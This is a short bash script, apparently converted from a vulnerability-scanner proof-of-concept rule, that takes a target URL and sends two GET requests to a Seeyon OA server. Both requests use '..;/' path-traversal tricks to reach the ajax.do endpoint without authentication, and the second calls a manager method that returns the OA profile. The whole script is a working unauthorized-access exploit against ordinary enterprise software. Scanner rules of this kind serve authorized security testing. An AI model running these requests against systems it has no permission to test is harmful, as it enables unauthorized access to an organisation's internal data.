#!/bin/bash
# Converted from pocs\seeyon-ajax-unauthorized-access.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/seeyon/thirdpartyController.do.css/..;/ajax.do"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe GET "$1/seeyon/personalBind.do.jpg/..;/ajax.do?method=ajaxAction&managerName=mMOneProfileManager&managerMethod=getOAProfile"
